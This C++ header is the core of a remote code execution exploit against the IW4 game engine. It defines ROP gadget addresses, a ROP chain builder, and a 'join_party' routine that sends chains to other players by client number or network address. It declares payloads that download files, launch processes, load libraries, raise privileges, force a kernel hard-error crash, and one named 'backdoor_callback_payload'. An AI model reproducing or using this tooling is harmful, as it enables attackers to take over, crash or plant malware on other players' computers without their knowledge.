//=====================================================================================

#pragma once

#include "../Engine/Engine.hpp"

//=====================================================================================

#define arg_empty void
#define stack_args esp
#define get_stack_args mov edi, stack_args
#define stack_arg(x) [edi + (x) * 0x4 + 0x4]
#define payload_args 0x642D9E4
#define get_payload_args mov edi, payload_args
#define payload_arg_offset(x) (payload_args + (x) * 0x4)
#define payload_arg(x) [edi + (x) * 0x4]
#define payload_end __asm nop \
					__asm nop \
					__asm nop \
					__asm nop

//=====================================================================================

namespace iw4
{
	namespace rce
	{
		constexpr auto text_buffer_size = 64;

		constexpr auto data_pointer = 0x6429ED8;
		constexpr auto memory_pointer = 0x642D798;
		constexpr auto payload_pointer = 0x642D8C8;

		template<typename type>
		struct virtual_stack
		{
			auto get() { return stack; }
			auto push(type value) { stack.push_back(value); }

			auto append(const std::vector<type>& value) { stack.insert(stack.end(), value.begin(), value.end()); }
			auto prepend(const std::vector<type>& value) { stack.insert(stack.begin(), value.begin(), value.end()); }

			auto clear() { stack.clear(); }
			auto data() { return stack.data(); }
			auto size() { return stack.size(); }

			auto type_size() { return sizeof(type); }

		private:

			std::vector<type> stack;
		};

		using stack_type = std::int32_t;
		using rop_gadgets = virtual_stack<stack_type>;

		static auto get_data_pointer(stack_type index) { return data_pointer + index * text_buffer_size; }

		static auto convert_to_stack_type(std::size_t value) { return std::stcast<stack_type>(value); }
		static auto convert_to_stack_type(void* value) { return std::recast<stack_type>(value); }
		static auto convert_to_stack_type(std::float_t value) { return *std::recast<stack_type*>(&value); }
		static auto convert_to_stack_type(char* value) { return *std::recast<stack_type*>(value); }
		static auto convert_to_data(stack_type* value) { return std::recast<char*>(value); }
		static auto convert_to_shellcode(void* start) -> std::string
		{
			constexpr auto eof_nop = 0x90909090;
			constexpr auto eof_int3 = 0xCCCCCCCC;

			auto length = 0u;

			for (;; length++)
			{
				auto opcodes = *std::recast<std::uint32_t*>(std::stcast<std::uint8_t*>(start) + length);

				if (opcodes == eof_nop || opcodes == eof_int3)
				{
					break;
				}
			}

			return { std::stcast<char*>(start), length };
		}

		class rop_chain
		{
		public:

			rop_chain();

			void reset();

			void write_byte(stack_type address, stack_type value);
			void write_short(stack_type address, stack_type value);
			void write_int(stack_type address, stack_type value);
			void write_float(stack_type address, std::float_t value);
			void write_vector(ImVec3* address, ImVec3 value);
			void write_data(stack_type address, std::string data);
			void cdecl_call(stack_type address, std::vector<stack_type> args = {}, bool pointer = false);
			void std_call(stack_type address, std::vector<stack_type> args = {}, bool pointer = true);
			void set_payload_arg(stack_type index, stack_type value);
			void add_payload(stack_type address, void* payload, std::vector<stack_type> args = {});
			void allocate_payload(stack_type address, stack_type size);
			void write_payload(stack_type address, void* payload);
			void execute_payload(stack_type address, std::vector<stack_type> args = {});
			void free_payload();

			rop_gadgets stack;
		};

		class join_party
		{
		public:
			static bool send(rop_chain& exploit, std::int32_t num);
			static bool send(rop_chain& exploit, structures::netadr_s adr);

		private:
			static bool prep(rop_chain& exploit, std::string& data);

			const static auto max_gadgets = max_clients + 118;
			const static auto valid_retaddr = 0x4C7892;
		};

		void restore_stack_payload(arg_empty);
		/// <summary>
		/// calls VirtualProtect
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpProcName = "VirtualProtect"</param>
		/// <param name="stack_arg(1):">DWORD flNewProtect</param>
		/// <param name="stack_arg(2):">SIZE_T dwSize</param>
		/// <param name="stack_arg(3):">LPVOID lpAddress</param>
		void virtual_protect_payload(arg_empty);
		/// <summary>
		/// calls DL_GetHTTPFileToDisk
		/// </summary>
		/// <param name="stack_arg(0):">overlappedTask* callback</param>
		/// <param name="stack_arg(1):">LPCSTR dst</param>
		/// <param name="stack_arg(2):">LPCSTR src</param>
		void download_file_payload(arg_empty);
		/// <summary>
		/// calls RtlAdjustPrivilege
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpModuleName = "ntdll.dll"</param>
		/// <param name="stack_arg(1):">LPCSTR lpProcName = "RtlAdjustPrivilege"</param>
		/// <param name="stack_arg(2):">BOOLEAN Enable</param>
		/// <param name="stack_arg(3):">ULONG Privilege</param>
		void adjust_privilege_payload(arg_empty);
		/// <summary>
		/// calls NtRaiseHardError
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpModuleName = "ntdll.dll"</param>
		/// <param name="stack_arg(1):">LPCSTR lpProcName = "NtRaiseHardError"</param>
		/// <param name="stack_arg(2):">HARDERROR_RESPONSE_OPTION ResponseOption</param>
		/// <param name="stack_arg(3):">NTSTATUS ErrorStatus</param>
		void kernel_error_payload(arg_empty);
		/// <summary>
		/// calls FreeLibrary
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpModuleName</param>
		void free_library_payload(arg_empty);
		/// <summary>
		/// calls GetUserNameA
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpProcName = "GetUserNameA"</param>
		/// <param name="stack_arg(1):">LPDWORD pcbBuffer</param>
		/// <param name="stack_arg(2):">LPSTR lpBuffer</param>
		void get_username_payload(arg_empty);
		/// <summary>
		/// calls GetCurrentDirectoryA
		/// </summary>
		/// <param name="stack_arg(0):">LPSTR lpBuffer</param>
		/// <param name="stack_arg(1):">DWORD nBufferLength</param>
		void get_directory_payload(arg_empty);
		/// <summary>
		/// calls CreateThread
		/// </summary>
		/// <param name="stack_arg(0):">LPTHREAD_START_ROUTINE lpStartAddress</param>
		void create_thread_payload(arg_empty);
		/// <summary>
		/// calls CreateProcessA
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpProcName = "CreateProcessA"</param>
		/// <param name="stack_arg(1):">LPPROCESS_INFORMATION lpProcessInformation</param>
		/// <param name="stack_arg(2):">LPSTARTUPINFOA lpStartupInfo</param>
		/// <param name="stack_arg(3):">LPCSTR lpApplicationName</param>
		void create_process_payload(arg_empty);
		/// <summary>
		/// calls UnhookFunc
		/// </summary>
		/// <param name="stack_arg(0):">LPCSTR lpModuleName = "GameOverlayRenderer.dll"</param>
		void disable_overlay_payload(arg_empty);
		/// <summary>
		/// calls TaskManager_ClearTask
		/// </summary>
		void download_callback_payload(arg_empty);
		/// <summary>
		/// calls ShellExecuteA
		/// </summary>
		/// <param name="payload_arg(0):">LPCSTR lpFile</param>
		void image_callback_payload(arg_empty);
		/// <summary>
		/// calls LoadLibraryA
		/// </summary>
		/// <param name="payload_arg(0):">LPCSTR lpLibFileName</param>
		void library_callback_payload(arg_empty);
		/// <summary>
		/// calls SystemParametersInfoA
		/// </summary>
		/// <param name="payload_arg(0):">PVOID pvParam</param>
		void wallpaper_callback_payload(arg_empty);
		/// <summary>
		/// calls PlaySoundA
		/// </summary>
		/// <param name="payload_arg(0):">LPCSTR lpProcName = "PlaySoundA"</param>
		/// <param name="payload_arg(1):">LPCSTR pszSound</param>
		void sound_callback_payload(arg_empty);
		/// <summary>
		/// calls LoadLibraryA
		/// </summary>
		/// <param name="payload_arg(0):">LPCSTR lpLibFileName</param>
		/// <param name="payload_arg(1):">int len</param>
		/// <param name="payload_arg(2):">const unsigned __int8* format</param>
		/// <param name="payload_arg(3):">const int clientNum</param>
		void backdoor_callback_payload(arg_empty);

		template <typename method>
		bool write_byte(std::int32_t num, stack_type address, stack_type value)
		{
			rop_chain exploit;

			exploit.write_byte(address, value);

			return method::send(exploit, num);
		}

		template <typename method>
		bool write_byte(structures::netadr_s adr, stack_type address, stack_type value)
		{
			rop_chain exploit;

			exploit.write_byte(address, value);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool write_short(std::int32_t num, stack_type address, stack_type value)
		{
			rop_chain exploit;

			exploit.write_short(address, value);

			return method::send(exploit, num);
		}

		template <typename method>
		bool write_short(structures::netadr_s adr, stack_type address, stack_type value)
		{
			rop_chain exploit;

			exploit.write_short(address, value);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool write_int(std::int32_t num, stack_type address, stack_type value)
		{
			rop_chain exploit;

			exploit.write_int(address, value);

			return method::send(exploit, num);
		}

		template <typename method>
		bool write_int(structures::netadr_s adr, stack_type address, stack_type value)
		{
			rop_chain exploit;

			exploit.write_int(address, value);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool write_float(std::int32_t num, stack_type address, std::float_t value)
		{
			rop_chain exploit;

			exploit.write_float(address, value);

			return method::send(exploit, num);
		}

		template <typename method>
		bool write_float(structures::netadr_s adr, stack_type address, std::float_t value)
		{
			rop_chain exploit;

			exploit.write_float(address, value);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool write_vector(std::int32_t num, ImVec3* address, ImVec3 value)
		{
			rop_chain exploit;

			exploit.write_vector(address, value);

			return method::send(exploit, num);
		}

		template <typename method>
		bool write_vector(structures::netadr_s adr, ImVec3* address, ImVec3 value)
		{
			rop_chain exploit;

			exploit.write_vector(address, value);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool write_data(std::int32_t num, stack_type address, std::string data)
		{
			rop_chain exploit;

			exploit.write_data(address, data);

			return method::send(exploit, num);
		}

		template <typename method>
		bool write_data(structures::netadr_s adr, stack_type address, std::string data)
		{
			rop_chain exploit;

			exploit.write_data(address, data);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool cdecl_call(std::int32_t num, stack_type address, std::vector<stack_type> args = {}, bool pointer = false)
		{
			rop_chain exploit;

			exploit.cdecl_call(address, args, pointer);

			return method::send(exploit, num);
		}

		template <typename method>
		bool cdecl_call(structures::netadr_s adr, stack_type address, std::vector<stack_type> args = {}, bool pointer = false)
		{
			rop_chain exploit;

			exploit.cdecl_call(address, args, pointer);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool std_call(std::int32_t num, stack_type address, std::vector<stack_type> args = {}, bool pointer = true)
		{
			rop_chain exploit;

			exploit.std_call(address, args, pointer);

			return method::send(exploit, num);
		}

		template <typename method>
		bool std_call(structures::netadr_s adr, stack_type address, std::vector<stack_type> args = {}, bool pointer = true)
		{
			rop_chain exploit;

			exploit.std_call(address, args, pointer);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool add_payload(std::int32_t num, void* payload, std::vector<stack_type> args = {})
		{
			rop_chain exploit;

			exploit.add_payload(memory_pointer, payload, args);

			return method::send(exploit, num);
		}

		template <typename method>
		bool add_payload(structures::netadr_s adr, void* payload, std::vector<stack_type> args = {})
		{
			rop_chain exploit;

			exploit.add_payload(memory_pointer, payload, args);

			return method::send(exploit, adr);
		}

		template <typename method>
		bool create_thread(std::int32_t num, void* payload, std::vector<stack_type> args = {})
		{
			rop_chain exploit;

			for (auto i{ 0u }; i < args.size(); i++)
				exploit.set_payload_arg(i, args[i]);

			exploit.write_data(payload_pointer, convert_to_shellcode(payload));

			if (!method::send(exploit, num))
				return false;

			exploit.add_payload(memory_pointer, &create_thread_payload, { payload_pointer });
			return method::send(exploit, num);
		}

		template <typename method>
		bool create_thread(structures::netadr_s adr, void* payload, std::vector<stack_type> args = {})
		{
			rop_chain exploit;

			for (auto i{ 0u }; i < args.size(); i++)
				exploit.set_payload_arg(i, args[i]);

			exploit.write_data(payload_pointer, convert_to_shellcode(payload));

			if (!method::send(exploit, adr))
				return false;

			exploit.add_payload(memory_pointer, &create_thread_payload, { payload_pointer });
			return method::send(exploit, adr);
		}

		template <typename method>
		bool format_string(std::int32_t num, stack_type address, std::string format, std::vector<stack_type> args = {})
		{
			rop_chain exploit;
			std::vector<std::int32_t> arguments;

			arguments.push_back(address);
			arguments.push_back(get_data_pointer(0));
			arguments.insert(arguments.end(), args.begin(), args.end());

			exploit.write_data(get_data_pointer(0), format);
			exploit.cdecl_call(offsets::sprintf, arguments);

			return method::send(exploit, num);
		}

		template <typename method>
		bool format_string(structures::netadr_s adr, stack_type address, std::string format, std::vector<stack_type> args = {})
		{
			rop_chain exploit;
			std::vector<std::int32_t> arguments;

			arguments.push_back(address);
			arguments.push_back(get_data_pointer(0));
			arguments.insert(arguments.end(), args.begin(), args.end());

			exploit.write_data(get_data_pointer(0), format);
			exploit.cdecl_call(offsets::sprintf, arguments);

			return method::send(exploit, adr);
		}

		namespace gadgets
		{
			constexpr auto pop_ecx = 0x4C2F80;
			constexpr auto pop_eax = 0x672CF8;
			constexpr auto pop_esi = 0x4012F7;
			constexpr auto pop_ebx_pop_ecx = 0x5719B7;
			constexpr auto mov_dwptr_ecx_eax = 0x45179E;
			constexpr auto mov_dwptr_ecx_ax = 0x56299B;
			constexpr auto mov_dwptr_ecx_al = 0x426E13;
			constexpr auto mov_eax_dwptr_eax = 0x4F8903;
			constexpr auto mov_eax_dwptr_ecx = 0x47953B;
			constexpr auto mov_dwptr_ebx_ecx_pop_ebx_pop_ecx = 0x5719B5;
			constexpr auto mov_dwptr_eax_esi_pop_esi = 0x478A68;
			constexpr auto add_eax_0x4 = 0x43351E;
			constexpr auto call_eax = 0x44D90B;
			constexpr auto jmp_eax = 0x62755F;
			constexpr auto push_0x8000_push_0x0_push_eax_call_ds_virtualfree = 0x5B79B4;
			constexpr auto mov_esp_ebp_pop_ebp = 0x401BF3;

			constexpr auto add_esp_0x4 = 0x40F6C0;
			constexpr auto add_esp_0x8 = 0x40155E;
			constexpr auto add_esp_0xC = 0x401504;
			constexpr auto add_esp_0x10 = 0x40493A;
			constexpr auto add_esp_0x14 = 0x40616E;
			constexpr auto add_esp_0x18 = 0x40ACA5;
			constexpr auto add_esp_0x1C = 0x40D7AC;
			constexpr auto add_esp_0x20 = 0x40DC44;

			const std::vector<stack_type> arg_count =
			{
				add_esp_0x4,
				add_esp_0x8,
				add_esp_0xC,
				add_esp_0x10,
				add_esp_0x14,
				add_esp_0x18,
				add_esp_0x1C,
				add_esp_0x20
			};
		}
	}
}

//=====================================================================================